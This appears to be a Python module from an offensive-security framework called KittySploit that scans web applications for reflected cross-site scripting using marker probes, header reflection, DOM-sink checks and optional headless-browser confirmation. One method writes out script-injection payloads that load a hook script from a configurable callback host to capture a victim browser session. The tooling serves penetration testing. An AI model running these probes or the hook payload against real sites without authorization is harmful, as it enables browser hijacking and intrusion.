#!/usr/bin/env python3
# -*- coding: utf-8 -*-

from __future__ import annotations

import urllib.parse
from typing import Any, Callable, Dict, List, Optional, Tuple
from urllib.parse import parse_qsl, urlparse

from kittysploit import *
from core.scanner.http.discovery import (
    build_injection_targets,
    merge_param_names,
    merge_scan_paths,
    parse_csv_option,
)
from lib.protocols.http.http_client import Http_client
from lib.protocols.http.xss_browser_hook import XssBrowserHookMixin
from lib.scanner.http.module_result import finalize_http_scanner_run
from lib.scanner.http.xss_browser_verify import verify_xss_in_browser, verify_xss_with_headers
from lib.scanner.http.xss_reflection import (
    GENERIC_PROBE_PAYLOADS,
    HEADER_REFLECTION_CANDIDATES,
    analyze_wrapped_payload_hit,
    deep_context,
    marker_token,
    max_severity,
    payloads_for_context,
    reflection_style,
    scan_dom_script_sinks,
    severity_to_finding_level,
    summarize_header_reflection,
    wrap_probe_value,
)


class Module(Auxiliary, Http_client, XssBrowserHookMixin):

    __info__ = {
        'name': 'XSS Scanner',
        'description': (
            'Context-aware reflected XSS: marker discovery, header reflection probes, '
            'response-anchored scoring, optional DOM sinks and Playwright confirmation'
        ),
        'author': 'KittySploit Team',
        'tags': ['web', 'xss', 'scanner', 'security', 'injection'],
        'references': [
            'https://owasp.org/www-community/attacks/xss/',
            'https://portswigger.net/web-security/cross-site-scripting',
            'https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html'],
    'agent': {
        'risk': 'active',
        'effects': ['network_probe'],
        'expected_requests': 2,
        'reversible': True,
        'approval_required': False,
        'produces': ['tech_hints', 'risk_signals', 'endpoints', 'params'],
        'cost': 1.0,
        'noise': 0.5,
        'value': 1.0,
        'idempotent': True,
        'isolation': 'none',
        'network_destinations': ['target_http', 'target_network'],
        'privileges_required': ['network_reachability'],
        'side_effects': ['network_traffic'],
        'success_validators': ['evidence_or_observation', 'no_message_only_session'],
        'requires':         {'min_endpoints': 0,
         'min_params': 1,
         'tech_hints_any': [],
         'tech_hints_all': [],
         'specializations_any': [],
         'risk_signals_any': ['xss'],
         'auth_session': False,
         'capabilities_any': [],
         'capabilities_all': [],
         'confidence_min': {},
         'confidence_min_any': {},
         'endpoint_pattern_any': [],
         'param_any': [],
         'api_surface_ready': False},
        'incompatible_when': {'tech_hints_any': [], 'risk_signals_any': []},
        'chain':         {'produces_capabilities': [{'capability': 'risk_signal', 'from_detail': ''}],
         'consumes_capabilities': [],
         'option_bindings': {},
         'suggested_followups': []},
    },
    }

    scan_paths = OptString(
        "",
        "Comma-separated paths/URLs to test (typically from crawler output)",
        required=False,
        advanced=True,
    )
    extra_paths = OptString(
        "",
        "Additional paths to include (e.g. login pages from recon)",
        required=False,
        advanced=True,
    )
    seed_params = OptString(
        "",
        "Comma-separated parameter names to prioritize (from crawler/recon)",
        required=False,
        advanced=True,
    )
    blind_fallback = OptBool(
        True,
        "When no crawl/recon surface exists, probe common params on / (noisier)",
        required=False,
        advanced=True,
    )
    test_post = OptBool(True, "Also run GET discoveries as POST on the same path", required=False, advanced=True)
    test_full = OptBool(
        False,
        "Payload-test every discovered param even when the marker did not reflect",
        required=False,
        advanced=True,
    )
    dom_scan = OptBool(True, "Report DOM source→sink candidates from the first response per path", required=False, advanced=True)
    max_payloads = OptPort(8, "Max context-aware payloads per reflecting parameter", required=False, advanced=True)
    stop_on_first = OptBool(
        True,
        "Stop payload tests for a parameter after the first High/Medium hit",
        required=False,
        advanced=True,
    )
    test_headers = OptBool(
        False,
        "Probe common request headers (Referer, X-Forwarded-For, …) for reflection",
        required=False,
        advanced=True,
    )
    verify_browser = OptBool(
        False,
        "Confirm High/Medium GET hits in headless Chromium (requires Playwright)",
        required=False,
        advanced=True,
    )
    verify_hook = OptBool(
        False,
        "After browser load, wait for a new browser_server session (hook PoC)",
        required=False,
        advanced=True,
    )
    verify_max = OptPort(3, "Max findings to run through browser confirmation", required=False, advanced=True)
    callback_host = OptString(
        "",
        "Reachable host or URL for browser_server hook scripts during verify_hook",
        required=False,
        advanced=True,
    )
    verify_timeout = OptPort(15, "Browser / hook verification timeout (seconds)", required=False, advanced=True)

    COMMON_PARAMS = [
        'q', 'query', 'search', 'filter', 'sort', 'order',
        'name', 'value', 'id', 'key', 'data', 'input',
        'message', 'comment', 'title', 'description',
        'user', 'username', 'email', 'content', 'text',
        'url', 'uri', 'link', 'redirect', 'return']

    def check(self):
        try:
            response = self.http_request(method="GET", path="/")
            if response and response.status_code in [200, 301, 302, 403, 404, 401]:
                return True
            return False
        except Exception:
            return False

    def _format_request_url(self, path: str, *, method: str = "GET", param: str = "", payload: str = "") -> str:
        try:
            def _gv(opt):
                if hasattr(opt, "value"):
                    return opt.value
                return opt

            target = _gv(self.target)
            port = int(_gv(self.port))
            protocol = "http"
            if hasattr(self, "ssl"):
                protocol = "https" if self._to_bool(_gv(self.ssl)) else "http"
            elif port == 443:
                protocol = "https"
            p = path if str(path).startswith("/") else f"/{path}"
            base = f"{protocol}://{target}:{port}{p}"
            if method == "POST" and param:
                pl = (payload or "")[:80].replace("\n", "\\n")
                return f"{base} [POST {param}={pl!r}]"
            return base
        except Exception:
            return str(path or "/")

    def _build_get_path(self, base_path: str, param_name: str, payload: str) -> str:
        base_path = base_path if str(base_path).startswith("/") else f"/{base_path}"
        parsed = urlparse(base_path)
        path_only = parsed.path or "/"
        params = dict(parse_qsl(parsed.query, keep_blank_values=True))
        params[param_name] = payload
        query = urllib.parse.urlencode(params)
        return f"{path_only}?{query}" if query else path_only

    def _normalized_request_path(self, base_path: str) -> str:
        base_path = base_path if str(base_path).startswith("/") else f"/{base_path}"
        parsed = urlparse(base_path)
        path_only = parsed.path or "/"
        if parsed.query:
            return f"{path_only}?{parsed.query}"
        return path_only

    def _discovered_targets(self) -> Tuple[List[str], List[str], List[Tuple[str, str]]]:
        paths = merge_scan_paths(
            parse_csv_option(self.scan_paths),
            parse_csv_option(self.extra_paths),
        )
        seed_params = merge_param_names(
            parse_csv_option(self.seed_params),
            fallback=self.COMMON_PARAMS,
            limit=32,
        )
        targets = build_injection_targets(paths, seed_params)
        return paths, seed_params, targets

    def _make_send_fn(
        self,
        base_path: str,
        param_name: str,
        method: str,
        *,
        extra_headers: Optional[Dict[str, str]] = None,
    ) -> Callable[[str], Tuple[Any, str]]:
        method = method.upper()
        headers = dict(extra_headers or {})

        def send_value(value: str) -> Tuple[Any, str]:
            if method == "GET":
                test_path = self._build_get_path(base_path, param_name, value)
                response = self.http_request(
                    method="GET",
                    path=test_path,
                    headers=headers or None,
                    allow_redirects=False,
                )
                return response, test_path
            post_data = {param_name: value}
            test_path = base_path if str(base_path).startswith("/") else f"/{base_path}"
            parsed = urlparse(test_path)
            post_path = parsed.path or "/"
            response = self.http_request(
                method="POST",
                path=post_path,
                data=post_data,
                headers=headers or None,
                allow_redirects=False,
            )
            return response, post_path

        return send_value

    def _discover_reflection(
        self,
        base_path: str,
        param: str,
        method: str,
        send_value: Callable[[str], Tuple[Any, str]],
    ) -> Optional[Dict[str, Any]]:
        token = marker_token()
        response, req_path = send_value(token)
        if not response:
            return None
        text = response.text or ""
        style, idx = reflection_style(text, token)
        if style == "none":
            return {
                "reflects": False,
                "marker": token,
                "style": style,
                "status_code": getattr(response, "status_code", 0),
                "response_text": text,
                "request_path": req_path,
            }
        ctx = deep_context(text, idx)
        return {
            "reflects": True,
            "marker": token,
            "style": style,
            "context_kind": ctx.kind,
            "context": ctx.detail,
            "status_code": getattr(response, "status_code", 0),
            "response_text": text,
            "request_path": req_path,
            "evidence_snippet": text[max(0, idx - 80) : idx + 80],
        }

    def _test_wrapped_payload(
        self,
        *,
        base_path: str,
        param: str,
        method: str,
        payload: str,
        context_kind: str,
        send_value: Callable[[str], Tuple[Any, str]],
    ) -> Dict[str, Any]:
        marker = marker_token()
        wrapped = wrap_probe_value(marker, payload)
        response, req_path = send_value(wrapped)
        if not response:
            return {"payload": payload, "vulnerable": False, "error": "No response"}
        text = response.text or ""
        analysis = analyze_wrapped_payload_hit(
            text,
            marker=marker,
            payload=payload,
            context_kind=context_kind,
        )
        request_url = self._format_request_url(
            req_path if method == "GET" else urlparse(base_path).path or "/",
            method=method,
            param=param,
            payload=payload,
        )
        indicators = [analysis.get("note") or ""]
        if analysis.get("confidence"):
            indicators.append(f"confidence={analysis['confidence']}")
        verify_url = ""
        if method == "GET" and req_path:
            verify_url = self._format_request_url(req_path)
        return {
            "payload": payload,
            "param": param,
            "method": method,
            "path": base_path,
            "location": "query" if method == "GET" else "body",
            "request_path": req_path,
            "request_url": request_url,
            "verify_url": verify_url,
            "vulnerable": bool(analysis.get("vulnerable")),
            "xss_type": analysis.get("xss_type"),
            "severity": analysis.get("severity"),
            "confidence": analysis.get("confidence"),
            "context": analysis.get("context"),
            "context_kind": context_kind,
            "indicators": [i for i in indicators if i],
            "evidence_snippet": text[max(0, text.find(marker) - 90) : text.find(marker) + 110] if marker in text else "",
            "status_code": getattr(response, "status_code", 0),
            "response_length": len(text),
        }

    def _scan_param(self, base_path: str, param: str, method: str) -> List[Dict[str, Any]]:
        send_value = self._make_send_fn(base_path, param, method)
        hits: List[Dict[str, Any]] = []
        discovery = self._discover_reflection(base_path, param, method, send_value)
        if not discovery:
            return hits

        test_full = bool(self._to_bool(getattr(self, "test_full", False)))
        if not discovery.get("reflects") and not test_full:
            return hits

        try:
            max_payloads = int(
                self.max_payloads.value if hasattr(self.max_payloads, "value") else self.max_payloads
            )
        except (TypeError, ValueError):
            max_payloads = 8
        stop_early = bool(self._to_bool(getattr(self, "stop_on_first", True)))

        context_kind = str(discovery.get("context_kind") or "unknown")
        if discovery.get("reflects"):
            payloads = payloads_for_context(context_kind, max_payloads=max_payloads)
        else:
            payloads = list(GENERIC_PROBE_PAYLOADS[:max_payloads])

        dom_enabled = bool(self._to_bool(getattr(self, "dom_scan", True)))
        if dom_enabled and discovery.get("response_text"):
            dom_hits = scan_dom_script_sinks(
                discovery["response_text"],
                self._format_request_url(base_path, method=method),
                status_code=int(discovery.get("status_code") or 0),
            )
            for dom in dom_hits:
                dom["param"] = param
                dom["method"] = method
                dom["path"] = base_path
                dom["request_url"] = self._format_request_url(base_path, method=method)
                hits.append(dom)

        for payload in payloads:
            result = self._test_wrapped_payload(
                base_path=base_path,
                param=param,
                method=method,
                payload=payload,
                context_kind=context_kind,
                send_value=send_value,
            )
            hits.append(result)
            if result.get("vulnerable") and stop_early:
                sev = str(result.get("severity") or "").title()
                if sev in {"High", "Medium"}:
                    break
        return hits

    def _scan_headers(self, base_path: str) -> List[Dict[str, Any]]:
        if not bool(self._to_bool(getattr(self, "test_headers", False))):
            return []
        req_path = self._normalized_request_path(base_path)
        verify_url = self._format_request_url(req_path)
        try:
            max_payloads = int(
                self.max_payloads.value if hasattr(self.max_payloads, "value") else self.max_payloads
            )
        except (TypeError, ValueError):
            max_payloads = 8
        stop_early = bool(self._to_bool(getattr(self, "stop_on_first", True)))
        hits: List[Dict[str, Any]] = []

        for header_name in HEADER_REFLECTION_CANDIDATES:
            token = marker_token()
            response = self.http_request(
                method="GET",
                path=req_path,
                headers={header_name: token},
                allow_redirects=False,
            )
            if not response:
                continue
            text = response.text or ""
            summary = summarize_header_reflection(
                header_name,
                token,
                text,
                status_code=int(getattr(response, "status_code", 0) or 0),
            )
            if not summary:
                continue

            context_kind = str(summary.get("context_kind") or "unknown")
            style = str(summary.get("reflection_style") or "none")
            if style == "none":
                continue

            payloads = (
                payloads_for_context(context_kind, max_payloads=max_payloads)
                if style == "raw"
                else list(GENERIC_PROBE_PAYLOADS[: max(2, max_payloads // 2)])
            )

            for payload in payloads:
                marker = marker_token()
                wrapped = wrap_probe_value(marker, payload)
                resp2 = self.http_request(
                    method="GET",
                    path=req_path,
                    headers={header_name: wrapped},
                    allow_redirects=False,
                )
                if not resp2:
                    continue
                body2 = resp2.text or ""
                analysis = analyze_wrapped_payload_hit(
                    body2,
                    marker=marker,
                    payload=payload,
                    context_kind=context_kind,
                )
                result = {
                    "payload": payload,
                    "param": header_name,
                    "method": "GET",
                    "path": base_path,
                    "location": "header",
                    "request_path": req_path,
                    "request_url": f"{verify_url} [header {header_name}]",
                    "verify_url": verify_url,
                    "verify_header": header_name,
                    "verify_header_value": wrapped,
                    "vulnerable": bool(analysis.get("vulnerable")),
                    "xss_type": analysis.get("xss_type") or "Header reflected XSS",
                    "severity": analysis.get("severity"),
                    "confidence": analysis.get("confidence"),
                    "context": analysis.get("context"),
                    "context_kind": context_kind,
                    "indicators": [summary.get("note", ""), analysis.get("note", "")],
                    "evidence_snippet": summary.get("evidence_snippet", ""),
                    "status_code": getattr(resp2, "status_code", 0),
                }
                hits.append(result)
                if result.get("vulnerable") and stop_early:
                    sev = str(result.get("severity") or "").title()
                    if sev in {"High", "Medium"}:
                        break
        return hits

    def _hook_probe_payload(self, context_kind: str) -> str:
        callback = ""
        if hasattr(self, "callback_host"):
            callback = str(
                self.callback_host.value if hasattr(self.callback_host, "value") else self.callback_host
            ).strip()
        script_url = f"{self.resolve_hook_base_url(callback).rstrip('/')}/xss.js"
        if str(context_kind or "").startswith("js"):
            return (
                f"';var s=document.createElement('script');s.src='{script_url}';"
                f"document.head.appendChild(s);//"
            )
        return f'"><script src="{script_url}"></script>'

    def _browser_verify_findings(self, findings: List[Dict[str, Any]]) -> None:
        if not bool(self._to_bool(getattr(self, "verify_browser", False))):
            return
        try:
            verify_max = int(
                self.verify_max.value if hasattr(self.verify_max, "value") else self.verify_max
            )
        except (TypeError, ValueError):
            verify_max = 3
        try:
            timeout_s = int(
                self.verify_timeout.value if hasattr(self.verify_timeout, "value") else self.verify_timeout
            )
        except (TypeError, ValueError):
            timeout_s = 15
        timeout_ms = max(5, timeout_s) * 1000
        use_hook = bool(self._to_bool(getattr(self, "verify_hook", False)))
        verified = 0

        print_status("Browser verification (Playwright)...")
        for hit in findings:
            if verified >= verify_max:
                break
            if str(hit.get("severity") or "").title() not in {"High", "Medium"}:
                continue
            url = str(hit.get("verify_url") or "").strip()
            if not url:
                hit["browser_verification"] = "browser-skipped"
                continue

            header_name = hit.get("verify_header")
            header_value = hit.get("verify_header_value")
            if use_hook and self._get_browser_server():
                hook_payload = self._hook_probe_payload(str(hit.get("context_kind") or "html"))
                marker = marker_token()
                wrapped = wrap_probe_value(marker, hook_payload)
                if header_name:
                    header_value = wrapped
                    hit["verify_header_value"] = wrapped
                elif str(hit.get("method") or "").upper() == "GET" and hit.get("param"):
                    probe_path = self._build_get_path(
                        hit.get("path") or "/",
                        str(hit.get("param")),
                        wrapped,
                    )
                    url = self._format_request_url(probe_path)

            if header_name and header_value:
                result = verify_xss_with_headers(
                    url,
                    {str(header_name): str(header_value)},
                    timeout_ms=timeout_ms,
                )
            else:
                if str(hit.get("method") or "").upper() != "GET":
                    hit["browser_verification"] = "browser-skipped"
                    continue
                if hit.get("payload") and hit.get("param") and not use_hook:
                    marker = marker_token()
                    wrapped = wrap_probe_value(marker, str(hit["payload"]))
                    probe_path = self._build_get_path(
                        hit.get("path") or "/",
                        str(hit.get("param")),
                        wrapped,
                    )
                    url = self._format_request_url(probe_path)
                result = verify_xss_in_browser(url, timeout_ms=timeout_ms)

            hit["browser_verification"] = result.get("status")
            if result.get("dialog"):
                hit.setdefault("indicators", []).append(f"dialog={result['dialog'][:80]}")
            verified += 1
            print_info(
                f"Browser verify | {hit.get('param')} | {result.get('status')} "
                f"| {url[:96]}"
            )

            if use_hook:
                server = self._get_browser_server()
                if not server:
                    hit["hook_verification"] = "hook-unavailable"
                else:
                    known = set((getattr(server, "sessions", {}) or {}).keys())
                    sid = self.wait_for_browser_session(
                        timeout=float(timeout_s),
                        poll_interval=1.5,
                        known_sessions=known,
                    )
                    hit["hook_verification"] = "hook-confirmed" if sid else "hook-failed"
                    if sid:
                        hit.setdefault("indicators", []).append(f"browser_session={sid}")
                        hit["severity"] = "High"
                        hit["confidence"] = "Firm"
                        print_success(f"Hook session registered: {sid}")

    def _collect_probe_paths(self, discovered_paths: List[str]) -> List[str]:
        if discovered_paths:
            return discovered_paths
        return ["/"]

    def run(self):
        self.vulnerabilities = []
        self.test_results = []

        if not self.check():
            print_error("Target is not reachable, aborting XSS scan.")
            self.vulnerability_info = {"reason": "Target is not reachable", "severity": "Info"}
            return False

        print_status("Starting XSS scan (marker discovery + context-aware probes)...")
        print_info(f"Target: {self.target}")
        print_info("")

        discovered_paths, _seed_params, discovered_targets = self._discovered_targets()
        use_blind = bool(self._to_bool(getattr(self, "blind_fallback", True)))
        test_post = bool(self._to_bool(getattr(self, "test_post", True)))

        xss_print_keys: set = set()
        xss_live_cap = 48
        xss_live_printed = 0

        def _record_results(batch: List[Dict[str, Any]]) -> None:
            nonlocal xss_live_printed
            for result in batch:
                self.test_results.append(result)
                if not result.get("vulnerable"):
                    continue
                self.vulnerabilities.append(result)
                key = (result.get("method"), result.get("param"), result.get("path"))
                if key in xss_print_keys or xss_live_printed >= xss_live_cap:
                    continue
                xss_print_keys.add(key)
                xss_live_printed += 1
                pl_show = result.get("payload") or result.get("note") or ""
                pl_show = pl_show if len(str(pl_show)) <= 100 else (str(pl_show)[:97] + "…")
                print_success(
                    f"[!] XSS signal | {result.get('method')} {result.get('request_url', '')} "
                    f"| param={result.get('param')} | {result.get('xss_type', 'Unknown')} "
                    f"| sev={result.get('severity')} conf={result.get('confidence')} "
                    f"| payload={pl_show!r}"
                )

        if discovered_targets:
            print_status(
                f"Scanning discovered surface ({len(discovered_targets)} path/param pair(s) "
                f"from {len(discovered_paths)} path(s))..."
            )
            print_info("")
            probe_paths = self._collect_probe_paths(discovered_paths)
            if bool(self._to_bool(getattr(self, "test_headers", False))):
                print_status("Testing request-header reflection...")
                for base_path in probe_paths:
                    print_info(f"Header probe: {base_path}")
                    _record_results(self._scan_headers(base_path))
                print_info("")
            for base_path, param in discovered_targets:
                print_info(f"GET probe: {base_path} [param={param}]")
                _record_results(self._scan_param(base_path, param, "GET"))
                if test_post:
                    print_info(f"POST probe: {base_path} [param={param}]")
                    _record_results(self._scan_param(base_path, param, "POST"))
        elif not use_blind:
            print_warning("No crawl/recon surface and blind_fallback disabled — nothing to scan.")
            print_info("Tip: run auxiliary/scanner/http/crawler first or pass scan_paths/seed_params.")
            self.vulnerability_info = {"reason": "No discovered endpoints to test", "severity": "Info"}
            return self.module_result(success=True)
        else:
            print_warning("No crawl surface — limited fallback on / with common parameters.")
            print_info("Tip: run crawler first for better coverage with fewer requests.")
            print_info("")
            if bool(self._to_bool(getattr(self, "test_headers", False))):
                _record_results(self._scan_headers("/"))
            for param in self.COMMON_PARAMS[:10]:
                print_info(f"Fallback GET: / [param={param}]")
                _record_results(self._scan_param("/", param, "GET"))

        self._browser_verify_findings(self.vulnerabilities)

        print_info("")
        print_status("=" * 60)
        print_status("XSS Scan Summary")
        print_status("=" * 60)
        print_info(f"Total probe records: {len(self.test_results)}")
        print_info(f"Actionable signals: {len(self.vulnerabilities)}")
        print_status("=" * 60)
        print_info("")

        if self.vulnerabilities:
            print_warning("XSS signals detected:")
            table_data = []
            for vuln in self.vulnerabilities[:20]:
                payload_short = str(vuln.get("payload") or vuln.get("note") or "")[:40]
                indicators = ", ".join(vuln.get("indicators") or [])[:80]
                table_data.append([
                    vuln.get("param", "N/A"),
                    vuln.get("method", "GET"),
                    str(vuln.get("request_url") or "")[:72],
                    vuln.get("severity", ""),
                    payload_short,
                    indicators,
                ])
            if table_data:
                print_table(["Parameter", "Method", "URL", "Severity", "Payload", "Indicators"], table_data)
            print_info("")
        else:
            print_info("No actionable XSS signals during this run.")

        overall = severity_to_finding_level(max_severity(self.vulnerabilities))
        return finalize_http_scanner_run(
            self,
            self.vulnerabilities,
            title="Cross-Site Scripting (XSS)",
            severity=overall if self.vulnerabilities else "medium",
            category="xss",
            findings_key="xss_findings",
            dedupe_keys=("method", "param", "path", "location"),
        )